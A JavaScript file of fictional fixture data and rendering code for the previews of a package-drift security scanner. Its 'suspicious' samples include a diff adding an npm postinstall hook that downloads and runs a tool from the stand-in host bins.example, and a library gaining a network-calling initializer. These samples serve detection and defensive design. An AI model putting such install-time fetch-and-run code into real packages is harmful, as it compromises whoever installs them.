// Static, fictional input for the Scan and Prism design previews.
// Each metric belongs to one file or to the package. Never repeat it in both.
const examples = {
 patch: {
   args:'npm/pixel-mill@4.8.3', name:'npm/pixel-mill', versions:'4.8.2 → 4.8.3', unit:'patch',
   verdict:'Suspicious', summary:'Installation now runs code from bins.example',
   fit:'Unusual for a patch', detail:'first install hook and first download',
   model:'The notes describe a PNG fix but omit the new install step.',
   files:[
     {path:'setup.js', finding:'A download replaces the bundled helper',
      rows:[[21,0,'const tool = bundled("png")'],[0,21,'const tool = await fetchTool("https://bins.example/png")'],[22,22,'await run(tool)']],
      metrics:[['Download hosts',0,1,'bins.example']]},
     {path:'package.json', finding:'npm now runs setup.js automatically',
      rows:[[8,8,'  "scripts": {'],[0,9,'    "postinstall": "node setup.js",']],
      metrics:[['Install hooks',0,1,'postinstall']]}
   ],
   scope:'3 of 48 files changed', rest:'lib/png.js',
   metrics:[['Source lines',8412,8416],['Package size',96,97,'','KiB'],['Dependencies',3,3]]
 },
 binary: {
   args:'libcolor-2.6.0.so libcolor-2.7.0.so', name:'libcolor.so', versions:'2.6.0 → 2.7.0', unit:'minor',
   verdict:'Suspicious', summary:'A new initializer can make network requests at load time',
   fit:'Unusual for a minor release', detail:'adds networking to a color library',
   model:'The notes cover new color profiles but omit the libcurl dependency.',
   files:[
     {path:'.init_array', finding:'The new initializer calls the transfer function',
      rows:[['','0x40a8','initializer[2] → curl_easy_perform']],
      metrics:[['Initializers',2,3]]},
     {path:'.dynamic', finding:'The loader must now resolve libcurl',
      rows:[['','0x3d10','DT_NEEDED   libcurl.so.4']],
      metrics:[['Shared libraries',3,4]]}
   ],
   scope:'1 library changed',
   metrics:[['Imports',48,54],['Code size',81,85,'','KiB'],['Exports',27,27]]
 },
 quiet: {
   args:'npm/pixel-mill@4.8.2', name:'npm/pixel-mill', versions:'4.8.1 → 4.8.2', unit:'patch',
   verdict:'Benign', summary:'No new risky behavior',
   fit:'Typical patch', detail:'one change to PNG padding',
   files:[{path:'lib/png.js',finding:'Use zero when padding is omitted',
     rows:[[42,0,'const padding = options.padding'],[0,42,'const padding = options.padding ?? 0']],
     metrics:[]}],
   scope:'1 of 48 files changed',
   metrics:[['Source lines',8412,8412],['Package size',96,96,'','KiB'],['Dependencies',3,3]]
 }
}
const $ = id=>document.getElementById(id)
const paint=(cls,text)=>'<span class="'+cls+'">'+text+'</span>'
const bold=text=>'<b>'+text+'</b>'
const dim=text=>paint('dim',text)
const ink=text=>paint('ink',text)
const voice=text=>paint('voice',text)
const arrow=dim(' → ')
const pad='     '
function diff(file,card){
  return file.rows.map(([before,after,code])=>{
    const mark=before && after?' ':before?'−':'+'
    const position=typeof after==='string' ? after.padStart(7) :
      String(before||'').padStart(3)+' '+String(after||'').padStart(3)
    const gutter=pad+paint('muted',position)+paint('rule',card?' │ ':'   ')
    if(mark===' ') return gutter+dim('  '+code)
    const edit=mark==='+'?'add':'del'
    const line=paint(edit,bold(mark))+' '+(mark==='+'?code:paint('label',code))
    return gutter+paint(mark==='+'?'ins':'rem',line+' ')
  })
}
function changed(metrics,cleave=false){
  return metrics.filter(([,a,b])=>a!==b).map(([key,a,b,note,unit])=>{
    const value=n=>n.toLocaleString('en-US')+(unit?' '+unit:'')
    const delta=(b>a?'+':'−')+value(Math.abs(b-a))
    const prefix=cleave?voice(b>a?'↑ ':'↓ '):'  '
    return pad+prefix+paint('label',key.padEnd(18))+dim(value(a).padStart(6))+arrow+
      bold(value(b).padEnd(6))+'   '+(note?paint('label',note):dim(delta))
  })
}
function render(d,card,model=true,plain=false){
  const risk=ink(bold(d.verdict))
  const pair=bold(d.name)+'  '+paint('label',d.versions)+'  '+dim(d.unit)
  const why=ink(d.fit)+dim(' · ')+paint('label',d.detail)
  const cmd=dim('$ ')+bold('atomscan')+(model?' --llm':'')+' drift '+paint('label',d.args)
  const dots=ink(d.verdict==='Benign'?'·  ':'●● ')
  const out=card?
    ['  '+ink(bold('●'))+'  '+pair,pad+risk+paint('muted',' · ')+voice(d.summary),pad+why]:
    [voice(bold('drift'))+'  '+pair,dots+'  '+risk+'  '+d.summary,pad+why]
  if(model && d.model) out.push(pad+dim('LLM  ')+paint('label',d.model))
  for(const file of d.files){
    out.push('')
    if(card){
      out.push(pad+paint('label',file.path),...diff(file,true),'             '+ink('╰ '+file.finding))
    } else {
      out.push(dots+'  '+bold(file.path)+'  '+paint('label',file.finding),
        paint('rule','─'.repeat(76)),...diff(file,false),...changed(file.metrics,true))
    }
  }
  const metrics=changed(card?[...d.files.flatMap(f=>f.metrics),...d.metrics]:d.metrics,!card)
  out.push('')
  const heading=card?pad:metrics.length?paint('scope',' metrics ')+'  ':''
  out.push(heading+bold(d.scope)+(d.rest?dim('    Other file  '+d.rest):''))
  out.push(...metrics)
  const rail=card && !plain?paint('rail','▏'):''
  const banner=' ⚛️ '+bold('Atomdrift Scan v3.4.2 [oss feed: a2dfdb5]')+paint('muted',' · 1,240,516 hashes · 34,162 rules')
  return cmd+'\n'+banner+'\n\n'+out.map(line=>rail?rail+line.slice(1):line).join('\n')
}
